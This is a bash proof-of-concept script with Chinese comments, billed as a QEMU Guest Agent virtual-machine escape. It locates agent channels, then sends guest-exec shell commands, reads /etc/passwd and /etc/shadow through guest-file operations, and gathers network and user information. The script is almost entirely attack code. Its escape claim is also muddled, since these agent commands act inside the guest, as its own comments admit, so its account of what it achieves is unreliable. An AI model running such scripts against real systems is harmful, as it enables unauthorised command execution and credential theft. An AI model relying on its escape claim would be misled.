#!/bin/bash
# ============================================================
# QEMU Guest Agent 逃逸 PoC
# 用途: 利用 QEMU Guest Agent 从虚拟机逃逸到宿主机
# 警告: 仅用于授权安全测试
# ============================================================

set -euo pipefail

# 颜色定义
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

log_info()  { echo -e "${GREEN}[+]${NC} $*"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $*"; }
log_error() { echo -e "${RED}[-]${NC} $*"; }
log_step()  { echo -e "[*] $*"; }

# 全局变量
GA_SOCKET=""
GA_TRANSPORT=""

# ============================================================
# 检测 QEMU/KVM 环境
# ============================================================
detect_qemu() {
    log_step "检测 QEMU/KVM 环境..."
    local is_qemu=0

    # 方法1: DMI 信息
    if [ -d /sys/class/dmi/id ]; then
        local sys_vendor bios_vendor product_name
        sys_vendor=$(cat /sys/class/dmi/id/sys_vendor 2>/dev/null) || sys_vendor=""
        bios_vendor=$(cat /sys/class/dmi/id/bios_vendor 2>/dev/null) || bios_vendor=""
        product_name=$(cat /sys/class/dmi/id/product_name 2>/dev/null) || product_name=""

        if echo "${sys_vendor}${bios_vendor}${product_name}" | grep -qi "qemu\|kvm\|bochs"; then
            log_info "DMI 确认: QEMU/KVM 环境"
            log_info "  sys_vendor: ${sys_vendor}"
            log_info "  bios_vendor: ${bios_vendor}"
            log_info "  product_name: ${product_name}"
            is_qemu=1
        fi
    fi

    # 方法2: CPU 信息
    if grep -qi "qemu\|kvm" /proc/cpuinfo 2>/dev/null; then
        log_info "CPU 信息中检测到 QEMU/KVM 标记"
        is_qemu=1
    fi

    # 方法3: PCI 设备
    if lspci 2>/dev/null | grep -qi "qemu\|virtio"; then
        log_info "PCI 设备检测到 QEMU/virtio 设备"
        is_qemu=1
    fi

    # 方法4: 检查 /dev/virtio-ports
    if [ -d /dev/virtio-ports ]; then
        log_info "存在 /dev/virtio-ports (virtio 串口设备)"
        is_qemu=1
    fi

    # 方法5: 内核模块
    if lsmod 2>/dev/null | grep -qi "virtio\|kvm\|vhost"; then
        log_info "内核模块中发现 virtio/kvm 模块"
        is_qemu=1
    fi

    if [ $is_qemu -eq 0 ]; then
        log_warn "未检测到 QEMU/KVM 环境"
    fi
    return $((1 - is_qemu))
}

# ============================================================
# 查找 Guest Agent 通信通道
# ============================================================
find_ga_socket() {
    log_step "查找 Guest Agent 通信通道..."

    # 通道类型1: virtio-serial 端口 (最常见)
    local virtio_paths=(
        "/dev/virtio-ports/org.qemu.guest_agent.0"
        "/dev/virtio-ports/qemu.guest_agent.0"
        "/dev/virtio-ports/org.qemu.guest_agent"
        "/dev/virtio-ports/ovirt-guest-agent.0"
        "/dev/virtio-ports/com.redhat.spice.0"
    )

    for path in "${virtio_paths[@]}"; do
        if [ -e "$path" ]; then
            log_info "找到 virtio-serial 通道: ${path}"
            GA_SOCKET="$path"
            GA_TRANSPORT="virtio-serial"
            return 0
        fi
    done

    # 通道类型2: ISA 串口设备
    local isa_paths=(
        "/dev/ttyS0"
        "/dev/ttyS1"
        "/dev/ttyS2"
    )

    for path in "${isa_paths[@]}"; do
        if [ -e "$path" ]; then
            log_info "找到 ISA 串口: ${path}"
            GA_SOCKET="$path"
            GA_TRANSPORT="isa-serial"
        fi
    done

    # 通道类型3: UNIX 域套接字
    local sock_paths=(
        "/run/qemu-guest-agent.sock"
        "/var/run/qemu-guest-agent.sock"
        "/tmp/qga.sock"
    )

    for path in "${sock_paths[@]}"; do
        if [ -S "$path" ]; then
            log_info "找到 UNIX 套接字: ${path}"
            GA_SOCKET="$path"
            GA_TRANSPORT="unix-socket"
            return 0
        fi
    done

    # 通道类型4: vsock (Virtio Socket)
    if [ -e /dev/vsock ]; then
        log_info "存在 vsock 设备"
        GA_TRANSPORT="vsock"
    fi

    log_warn "未找到明确的 GA 通信通道"
    return 1
}

# ============================================================
# 发送 QGA JSON 命令
# 参数: $1 = JSON 命令字符串
# ============================================================
send_qga_command() {
    local json_cmd="$1"
    local timeout="${2:-5}"

    if [ -z "$GA_SOCKET" ]; then
        log_error "GA_SOCKET 未设置"
        return 1
    fi

    log_step "发送 QGA 命令: ${json_cmd}"

    case "$GA_TRANSPORT" in
        virtio-serial)
            if command -v socat &>/dev/null; then
                echo "$json_cmd" | timeout "$timeout" socat - UNIX-CONNECT:"$GA_SOCKET" 2>/dev/null
                return $?
            fi
            echo "$json_cmd" > "$GA_SOCKET"
            timeout "$timeout" cat "$GA_SOCKET" 2>/dev/null
            ;;
        unix-socket)
            if command -v socat &>/dev/null; then
                echo "$json_cmd" | timeout "$timeout" socat - UNIX-CONNECT:"$GA_SOCKET" 2>/dev/null
                return $?
            elif command -v nc &>/dev/null; then
                echo "$json_cmd" | timeout "$timeout" nc -U "$GA_SOCKET" 2>/dev/null
                return $?
            fi
            send_qga_python "$json_cmd" "$timeout"
            ;;
        *)
            send_qga_python "$json_cmd" "$timeout"
            ;;
    esac
}

# ============================================================
# 使用 Python 发送 QGA 命令 (通用回退方案)
# ============================================================
send_qga_python() {
    local json_cmd="$1"
    local timeout="$2"

    if ! command -v python3 &>/dev/null; then
        log_error "无可用的通信工具 (socat/nc/python3)"
        return 1
    fi

    GA_SOCKET="$GA_SOCKET" GA_CMD="$json_cmd" GA_TIMEOUT="$timeout" python3 << 'PYEOF'
import socket
import json
import sys
import os

socket_path = os.environ.get('GA_SOCKET', '')
json_cmd = os.environ.get('GA_CMD', '')
timeout_val = int(os.environ.get('GA_TIMEOUT', '5'))

try:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(timeout_val)
    s.connect(socket_path)

    s.sendall((json_cmd + '\n').encode('utf-8'))

    response = b''
    while True:
        try:
            chunk = s.recv(4096)
            if not chunk:
                break
            response += chunk
            try:
                json.loads(response.decode('utf-8', errors='replace'))
                break
            except json.JSONDecodeError:
                continue
        except socket.timeout:
            break

    s.close()

    if response:
        decoded = response.decode('utf-8', errors='replace')
        print(decoded)
    else:
        print('[!] 无响应')

except Exception as e:
    print(f'[-] 通信错误: {e}', file=sys.stderr)
    sys.exit(1)
PYEOF
}

# ============================================================
# 方法1: guest-exec 执行命令
# 通过 QGA 的 guest-exec 功能在客户机中执行命令
# ============================================================
method_guest_exec() {
    log_step "=== 方法1: guest-exec 命令执行 ==="

    log_step "步骤1: 查询 Guest Agent 信息..."
    local info_cmd='{"execute": "guest-info"}'
    local info_response
    info_response=$(send_qga_command "$info_cmd" 5) || true
    echo "  GA 信息: ${info_response:-无响应}"

    log_step "步骤2: 尝试 guest-exec..."
    local commands=("id" "hostname" "uname -a" "cat /etc/hostname" "ls /")

    for cmd in "${commands[@]}"; do
        echo ""
        log_info "执行: ${cmd}"
        local exec_cmd="{\"execute\": \"guest-exec\", \"arguments\": {\"path\": \"/bin/sh\", \"arg\": [\"-c\", \"${cmd}\"], \"capture-output\": true}}"
        local response
        response=$(send_qga_command "$exec_cmd" 10) || true
        echo "  响应: ${response:-无响应}"

        if command -v python3 &>/dev/null && [ -n "$response" ]; then
            local pid
            pid=$(echo "$response" | python3 -c "
import json, sys
try:
    r = json.loads(sys.stdin.read())
    print(r.get('return', {}).get('pid', ''))
except:
    pass
" 2>/dev/null) || true

            if [ -n "$pid" ]; then
                log_info "进程 PID: ${pid}"
                sleep 1
                local read_cmd="{\"execute\": \"guest-exec-status\", \"arguments\": {\"pid\": ${pid}}}"
                local status_response
                status_response=$(send_qga_command "$read_cmd" 5) || true
                echo "  执行状态: ${status_response:-无响应}"
            fi
        fi
    done

    return 0
}

# ============================================================
# 方法2: guest-file-read 读取客户机文件
# 通过 QGA 的文件操作接口读取文件
# ============================================================
method_guest_file_read() {
    log_step "=== 方法2: guest-file-read 文件读取 ==="

    local files=("/etc/passwd" "/etc/shadow" "/etc/hostname" "/etc/resolv.conf" "/proc/version")

    for filepath in "${files[@]}"; do
        echo ""
        log_info "读取: ${filepath}"
        local open_cmd="{\"execute\": \"guest-file-open\", \"arguments\": {\"path\": \"${filepath}\", \"mode\": \"r\"}}"
        local open_response
        open_response=$(send_qga_command "$open_cmd" 5) || true
        echo "  打开响应: ${open_response:-无响应}"

        if command -v python3 &>/dev/null && [ -n "$open_response" ]; then
            local handle
            handle=$(echo "$open_response" | python3 -c "
import json, sys
try:
    r = json.loads(sys.stdin.read())
    print(r.get('return', ''))
except:
    pass
" 2>/dev/null) || true

            if [ -n "$handle" ] && [ "$handle" != "None" ]; then
                log_info "文件句柄: ${handle}"
                local read_cmd="{\"execute\": \"guest-file-read\", \"arguments\": {\"handle\": ${handle}, \"count\": 4096}}"
                local read_response
                read_response=$(send_qga_command "$read_cmd" 5) || true
                echo "  内容: ${read_response:-无响应}"

                local close_cmd="{\"execute\": \"guest-file-close\", \"arguments\": {\"handle\": ${handle}}}"
                send_qga_command "$close_cmd" 3 >/dev/null 2>&1 || true
            fi
        fi
    done

    return 0
}

# ============================================================
# 方法3: guest-network-get-interfaces 网络信息收集
# ============================================================
method_network_info() {
    log_step "=== 方法3: 网络接口信息收集 ==="

    local commands=(
        '{"execute": "guest-network-get-interfaces"}'
        '{"execute": "guest-get-host-name"}'
        '{"execute": "guest-get-timezone"}'
        '{"execute": "guest-get-users"}'
        '{"execute": "guest-get-osinfo"}'
    )

    for cmd in "${commands[@]}"; do
        echo ""
        log_info "查询: ${cmd}"
        local response
        response=$(send_qga_command "$cmd" 5) || true
        echo "  响应: ${response:-无响应}"
    done

    return 0
}

# ============================================================
# 主函数
# ============================================================
main() {
    echo "============================================"
    echo "  QEMU Guest Agent 逃逸 PoC"
    echo "  仅用于授权安全测试"
    echo "============================================"
    echo ""

    log_step "当前环境:"
    echo "  用户: $(id)"
    echo "  内核: $(uname -r)"
    echo "  PID: $$"
    echo ""

    detect_qemu || true
    echo ""

    find_ga_socket || {
        log_error "未找到 Guest Agent 通信通道"
        log_warn "可能原因: GA 未配置、通道名称不同、权限不足"
        exit 1
    }
    echo ""

    export GA_SOCKET GA_TRANSPORT

    case "${1:-all}" in
        1|exec)     method_guest_exec ;;
        2|read)     method_guest_file_read ;;
        3|network)  method_network_info ;;
        all)
            method_guest_exec || true
            echo ""
            method_guest_file_read || true
            echo ""
            method_network_info || true
            ;;
        *)
            echo "用法: $0 [方法编号|方法名]"
            echo "  1/exec     - guest-exec 命令执行"
            echo "  2/read     - guest-file-read 文件读取"
            echo "  3/network  - 网络接口信息收集"
            echo "  all        - 依次尝试所有方法"
            exit 1
            ;;
    esac
}

main "$@"
